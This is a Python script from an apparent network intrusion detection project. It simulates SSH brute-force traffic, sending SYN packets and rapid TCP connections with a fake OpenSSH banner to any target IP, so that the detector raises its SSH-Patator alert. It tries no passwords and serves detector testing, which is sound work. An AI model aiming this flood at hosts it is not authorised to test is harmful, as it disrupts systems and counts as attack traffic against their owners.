"""
RINADS Attack Script — SSH Brute Force Simulation
===================================================

Simulates SSH brute force by rapidly connecting to port 22 on a target.
This generates the connection pattern that RINADS detects as SSH-Patator.

USAGE (as Admin):
    python scripts/attacks/ssh_brute.py <target_ip>
    python scripts/attacks/ssh_brute.py 192.168.43.1 --count 100

WARNING: Only use on YOUR OWN isolated network (phone hotspot).
"""

import os
import sys
import time
import socket
import argparse
import random

# Fix Windows encoding
if sys.platform == "win32":
    os.environ.setdefault("PYTHONIOENCODING", "utf-8")
    try:
        sys.stdout.reconfigure(encoding="utf-8")
        sys.stderr.reconfigure(encoding="utf-8")
    except Exception:
        pass

try:
    from scapy.all import IP, TCP, send
except ImportError:
    print("[!] Scapy not installed. Run: pip install scapy")
    sys.exit(1)

C_RED = "\033[91m"
C_YELLOW = "\033[93m"
C_GREEN = "\033[92m"
C_CYAN = "\033[96m"
C_BOLD = "\033[1m"
C_DIM = "\033[2m"
C_RESET = "\033[0m"


def ssh_brute_force(target, port=22, count=100, rate=0.05):
    """
    Simulate SSH brute force attack.

    Uses two methods:
    1. Raw TCP SYN packets to port 22 (Scapy) — always works
    2. Socket connections (when SSH is actually running)

    Args:
        target: Target IP address
        port: SSH port (default 22)
        count: Number of connection attempts
        rate: Delay between attempts in seconds
    """
    print(f"\n{C_YELLOW}{C_BOLD}")
    print("=" * 50)
    print("  RINADS Attack: SSH Brute Force")
    print("=" * 50)
    print(f"{C_RESET}")

    print(f"  {C_CYAN}Target:   {target}:{port}{C_RESET}")
    print(f"  {C_CYAN}Attempts: {count}{C_RESET}")
    print(f"  {C_CYAN}Rate:     {rate*1000:.0f}ms interval{C_RESET}")
    print(f"  {C_DIM}Simulating rapid SSH connection attempts...{C_RESET}")
    print()

    start = time.time()
    syn_sent = 0
    socket_attempts = 0
    socket_connected = 0

    # Phase 1: SYN flood to port 22 (fast, always works)
    print(f"  {C_YELLOW}Phase 1: SYN probes to port {port}...{C_RESET}")
    half = count // 2

    for i in range(half):
        src_port = random.randint(40000, 65535)
        pkt = IP(dst=target) / TCP(sport=src_port, dport=port, flags="S")

        try:
            send(pkt, verbose=False)
            syn_sent += 1
        except Exception as e:
            if syn_sent == 0:
                print(f"  {C_RED}Error: {e}. Run as Administrator.{C_RESET}")
                return
            break

        time.sleep(rate / 2)

        if (i + 1) % 25 == 0:
            print(f"  {C_DIM}  SYN probes: {syn_sent}/{half}{C_RESET}")

    # Phase 2: Full TCP connections to port 22 (simulates actual SSH attempts)
    print(f"  {C_YELLOW}Phase 2: TCP connection attempts...{C_RESET}")

    for i in range(count - half):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.5)
            result = s.connect_ex((target, port))
            socket_attempts += 1
            if result == 0:
                socket_connected += 1
                # Send some data to look like SSH handshake
                try:
                    s.send(b"SSH-2.0-OpenSSH_8.9\r\n")
                except Exception:
                    pass
            s.close()
        except Exception:
            socket_attempts += 1

        time.sleep(rate)

        if (i + 1) % 25 == 0:
            print(f"  {C_DIM}  Connections: {socket_attempts}/{count - half}{C_RESET}")

    elapsed = time.time() - start

    print(f"\n  {C_GREEN}{C_BOLD}SSH brute force complete!{C_RESET}")
    print(f"  {C_CYAN}  SYN probes:    {syn_sent}{C_RESET}")
    print(f"  {C_CYAN}  TCP connects:  {socket_attempts} ({socket_connected} accepted){C_RESET}")
    print(f"  {C_CYAN}  Total:         {syn_sent + socket_attempts} attempts{C_RESET}")
    print(f"  {C_CYAN}  Duration:      {elapsed:.1f}s{C_RESET}")
    print(f"\n  {C_DIM}Check live_capture.py terminal for SSH-Patator detection alerts{C_RESET}\n")


def main():
    parser = argparse.ArgumentParser(description="RINADS SSH Brute Force Attack")
    parser.add_argument("target", help="Target IP address (e.g., 192.168.43.1)")
    parser.add_argument("--port", "-p", type=int, default=22, help="SSH port (default: 22)")
    parser.add_argument("--count", "-c", type=int, default=100, help="Number of attempts (default: 100)")
    parser.add_argument("--rate", "-r", type=float, default=0.05, help="Delay between attempts in seconds (default: 0.05)")
    args = parser.parse_args()

    ssh_brute_force(args.target, args.port, args.count, args.rate)


if __name__ == "__main__":
    main()
